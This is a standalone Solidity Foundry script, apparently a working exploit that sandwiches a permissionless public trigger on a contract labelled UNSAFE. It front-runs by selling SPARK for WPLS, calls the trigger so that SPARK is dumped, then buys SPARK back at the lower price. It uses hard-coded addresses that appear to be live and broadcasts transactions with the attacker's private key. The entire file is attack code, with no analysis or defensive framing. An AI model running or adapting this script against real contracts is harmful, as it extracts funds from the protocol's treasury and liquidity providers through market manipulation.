// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

/// Standalone Foundry script (no forge-std dependency).
/// Reads PRIVATE_KEY, EXPLOIT_AMOUNT_SPARK, optional MIN_OUT_FRONT_WPLS / MIN_OUT_BACK_SPARK /
/// DEADLINE_SECONDS from env; RPC_URL is supplied to forge via --rpc-url.
/// Default run is a simulation unless forge is invoked with --broadcast (run.sh gates that).
interface Vm {
    function envUint(string calldata) external view returns (uint256);
    function envOr(string calldata, uint256) external view returns (uint256);
    function addr(uint256) external returns (address);
    function startBroadcast(uint256) external;
    function stopBroadcast() external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

contract Ex27Sandwich {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant SPARK  = 0x6386704cD6f7A584EA9D23cccA66aF7EBA5a727e;
    address constant WPLS   = 0xA1077a294dDE1B09bB078844df40758a5D0f9a27;
    address constant ROUTER = 0x76C08825b4A675FD6a17A244660BabeB4ADA79d5;
    address constant UNSAFE = 0x99Af6805aE3facA9aEc1987b4ba75868291D0Dcf;
    bytes4 constant TRIGGER_SELECTOR = 0xe1423962;

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        uint256 amountSpark = vm.envUint("EXPLOIT_AMOUNT_SPARK");
        uint256 minOutFront = vm.envOr("MIN_OUT_FRONT_WPLS", uint256(0));
        uint256 minOutBack = vm.envOr("MIN_OUT_BACK_SPARK", uint256(0));
        uint256 deadlineSeconds = vm.envOr("DEADLINE_SECONDS", uint256(120));
        address attacker = vm.addr(pk);

        require(IERC20(SPARK).balanceOf(attacker) >= amountSpark, "attacker SPARK balance < EXPLOIT_AMOUNT_SPARK");
        require(amountSpark > 0, "amount 0");

        address[] memory sellPath = new address[](2);
        sellPath[0] = SPARK;
        sellPath[1] = WPLS;
        address[] memory buyPath = new address[](2);
        buyPath[0] = WPLS;
        buyPath[1] = SPARK;

        emit log_named_address("attacker", attacker);
        emit log_named_uint("amountSpark", amountSpark);

        vm.startBroadcast(pk);
        IERC20(SPARK).approve(ROUTER, type(uint256).max);
        IERC20(WPLS).approve(ROUTER, type(uint256).max);

        // Tx 1: front-run sell A SPARK -> WPLS
        IRouter(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            amountSpark, minOutFront, sellPath, attacker, block.timestamp + deadlineSeconds
        );
        uint256 wplsOut = IERC20(WPLS).balanceOf(attacker);

        // Tx 2: permissionless public trigger (mint sDAI, burn LP sDAI, sync, dump SPARK -> WPLS to treasury)
        (bool ok, bytes memory ret) = UNSAFE.call(abi.encodeWithSelector(TRIGGER_SELECTOR));
        if (!ok) {
            assembly { revert(add(ret, 32), mload(ret)) }
        }

        // Tx 3: back-run buy SPARK with all WPLS from Tx 1
        IRouter(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            wplsOut, minOutBack, buyPath, attacker, block.timestamp + deadlineSeconds
        );
        vm.stopBroadcast();

        emit log_named_uint("wplsOut", wplsOut);
        emit log_named_uint("finalSpark", IERC20(SPARK).balanceOf(attacker));
    }
}
